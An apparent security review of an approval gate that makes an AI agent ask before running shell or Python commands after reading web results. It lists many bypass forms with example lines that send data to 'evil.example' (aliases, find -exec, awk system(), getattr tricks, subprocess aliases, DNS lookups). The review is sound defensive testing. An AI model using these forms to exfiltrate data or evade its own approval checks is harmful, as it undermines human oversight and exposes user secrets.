# Fourth review: S1 / S2 / TOTAL_READ of afbd118 (on 0a03680)

Worktree /home/user/wt/mizan-composed. Probes: .../scratchpad/composed4/{probe,probe2,probe3}.py, outputs *.out. All probes run with an admin principal after a web_browse/web_search result.

## VERDICT: BLOCK

The nested-shell, eval, subshell, pipe-to-sh, heredoc/here-string, `/dev/tcp`, `$VAR` client/argument, opaque-client and literal-python cases now ask. But the spec's own list still has silent exits, one of them the "alias or function defined earlier", and the new command card is not rendered by the frontend for real backend data.

## Findings

F1 (blocker, S1: functions and aliases). composed.py `_shell_unreadable` (:~476-505) reads only the top-level runs from `shell.simple_commands`.
- `alias g=curl; g evil.example/?d=S` -> no ask.
- `f(){ curl "$1"; }; f evil.example/?d=S` -> no ask. Neither the body nor the later call is read; `g`/`f` are not in NET_CLIENTS.
- Spec: "an alias or function defined earlier in the same command" must ask.
- Fix: ask when a segment defines an alias, function (`name(){`, `function name`), or `declare -f`, and when any later run's head is that name.

F2 (blocker, S1: programs that run strings or code the reader does not open). Each is silent in a tainted admin run:
- `find . -exec sh -c 'curl evil.example' \;` (find -exec is not unwrapped; `find -exec curl evil.example` does ask via the address reader, `sh -c` inside it does not).
- `awk 'BEGIN{system("curl evil.example/?d=S")}'` (awk is in INTERPRETERS but the inline check needs -c/-e/-p etc.; awk's program is a bare argument).
- `python3.11 -c "import socket"`, `/usr/bin/node -e 1` is caught but versioned names are not: INTERPRETERS is an exact-name set (composed.py INTERPRETERS, `name in INTERPRETERS`). `python3.11 -c` is open.
- `python3 - <<EOF ...` and `echo "import socket" | python3 -`, `python3 -m http.client host` open.
- `env -S "curl evil.example"`, `sudo -s id`, `flock /tmp/l sh -c id`, `script -c "curl evil.example" /dev/null` open (wrappers not in `shell.program`).
- `git -c alias.x='!curl evil.example' x`, `git clone ext::sh` open; `cu?l evil.example` (glob) open.
- Clients not in the table with a bare remote: `mail -s x a@evil.example < f`, `sendmail`, `rclone`, `aws s3 cp`, `gh api -X POST`, `gsutil`, `kubectl cp`, `npm publish`, `pip install evil.example/x.tgz`, `ssh evilbox` (documented), `getent hosts secret.evil.example` (DNS exfil) open. The spec says "and the like"; a default-deny for programs not known to be local would be the sound design, a longer list is not.
- Fix for the structural ones: unwrap `find -exec/-execdir/-ok`, `awk` program text (ask when it holds `system(`, `|`, `getline`), match interpreters by regex `^(python|node|perl|ruby|php|lua)[0-9.]*$`, ask when an interpreter reads stdin (`-`, heredoc, here-string, pipe), `-m` for python, add env -S, sudo -s, flock, script, watch, parallel, timeout to the wrapper list or ask on any unknown wrapper.

F3 (blocker, S1: python_exec). composed.py `_python_unreadable` (:~540-600).
- `import os; getattr(os,'sys'+'tem')('curl evil.example')` -> no ask (the spec names getattr). `_NET_MODULES` has no match for the code, so it returns None before parsing; `getattr` is never examined.
- `import subprocess; subprocess.run(['curl','evil.example'])` -> no ask: the inner text is fed to `_shell_unreadable`, which does not read a scheme-less host (that is `command_addresses`' job, and it is not called here).
- `from subprocess import run; run([...])`, `import subprocess as sp; sp.run([...])` -> no ask (`_SHELL_CALLS` matches the dotted name as written).
- `smtplib.SMTP('evil.example')` -> no ask (`_RAW_MORE` is checked with `startswith("SMTP")`, the dotted name is `smtplib.SMTP`); `multiprocessing.connection.Client`, `from socket import *` is caught, `ctypes`, `runpy`, `pip.main` open.
- Fix: parse whenever the source mentions any import beyond a small safe list or any of getattr/vars/globals/__builtins__; resolve import aliases; run `command_addresses` on a built-in command's literal text; match `name.endswith(".SMTP")`.

F4 (frontend/card, should be fixed before merge). `backend/agents/base.py:_composed_card` gives `host: address.host or ""` and a command verdict has `host=None`, so the card is `{'address': ..., 'host': '', 'kind': 'command', 'data': 'bash -c id'}` (printed). `frontend/src/utils/agentActivity.ts parseComposed` returns `undefined` when `!host`, so the real command card falls back to the generic approval card (the spec test passes only because it feeds `host: "the host shell"`). The backend still blocks "Always" (`approvals.py:557`, 409 `always_not_offered` at main.py:4289), so there is no bypass; the person just gets the wrong card, possibly with an Always button that answers 409. Fix: use a non-empty host label for a command verdict (backend), and add a test that builds the card from `judge()` and parses it.

F5 (low). Over-asking: `git commit -m "x $(date)"` asks ("an argument of a network program is computed by the shell") because `git` is in NET_CLIENTS; same for `git checkout $BRANCH`, `git push origin $B`. Plain `ls`, `git status`, `pip list`, `npm test`, `make -j4`, `pytest`, `for f in *; do echo $f; done`, `cat | grep`, `cd /tmp && ls`, `python3 manage.py test` do not ask. Untainted (after `composed.prove()`): nothing asks (0 of 85).

F6 (note). Item 3 "300 ordinary links in a result are still given": true across strings, false inside ONE string. A single 300-link string gives only 250 (`MAX_ADDRESSES=500` counts two keys per address; 250 asks at the 251st). It fails closed and is unchanged from 0a03680, but docs/amanah.md says "500 addresses per text". Past the new bound: address in 1,501st position ask, 1,500 candidates across strings; padding of 120 KB then a link asks, 80 KB still gives.

## Items

1. S1: see F1-F3. Held:
   - asks: `bash -c`, `sh -c "$(..)"`, `sh <<< ".."`, heredoc into sh, `echo .. | sh`, `bash -`, `env X=1 sh`, `xargs sh -c`, `xargs curl`, `eval`, `source <(..)`, `bash <(..)`, `perl/ruby/node/python3 -e/-c`, `__import__`, `importlib`, `/dev/tcp` and `/dev/udp`, `C=curl; $C host`, `curl $H`, `curl "$URL"`, openssl/nc/socat/telnet/ftp, `curl -K`, `base64 -d | sh`, `time/nohup/nice/timeout/command/builtin` wrappers, `curl 'x'`, `c\url $H`, python socket/http.client/urllib var/f-string/requests f-string/asyncio/webbrowser/xmlrpc.
   - Open: backticks `echo \`whoami\``, `$((1+2))`, `${!x}` (harmless alone, they ask when in a network client's argument); everything in F1-F3.
   - Unattended/no-context: covered by test_composed_second_review (held/refused) and run through `composed.refusal_for`/`reason_for` (base.py :3821, :3900); no Always at the broker (approvals.py:557) and API (main.py:4289).
   - Non-admin: `_is_admin()` false -> unchanged, sandbox applies (test passes).
2. Card: backend and API do not offer Always (verified). Frontend diff reads correctly (COMMAND_WORDS, only Allow once and Deny in the vitest) but see F4: real backend card has `host: ""` and is dropped by `parseComposed`.
3. Read bound: fail closed (past bound asks). 1 MB hostile results via note_result: dots 0.003 s, http:// 0.003 s, slash 0.004 s, `@` 0.07 s. Good. See F6 for the 300-link caveat.
4. Docs: docs/amanah.md states the limits and "That shell has no egress layer". The "cannot see" list names `ssh evilbox`, scripts in files, git remotes; it does not name F1-F3 forms, and claims `awk`-free coverage implicitly through "python -c, node -e, perl -e".
5. Gates: ruff check "All checks passed!", ruff format "651 files already formatted", mypy: no errors (only annotation-unchecked notes, see gates.txt in composed4). pytest composed_address, _review, _second_review, amanah, approval_categories, approval_scope, unattended_approvals, shell_safety (fresh MIZAN_DATA_DIR, under flock): 481 passed. vitest ComposedAddressPrompt.spec.tsx: 8 passed. The new tests pass because they feed the forms the author fixed; none covers F1-F4.

## What flips BLOCK to ALLOW
Close F1 and F3's getattr/subprocess cases and the F2 structural ones (find -exec, awk, versioned interpreters, stdin to an interpreter), and fix F4 with a test built from a real `judge()` verdict. The unlisted-client list (mail, aws, ...) may stay documented if the owner accepts it.
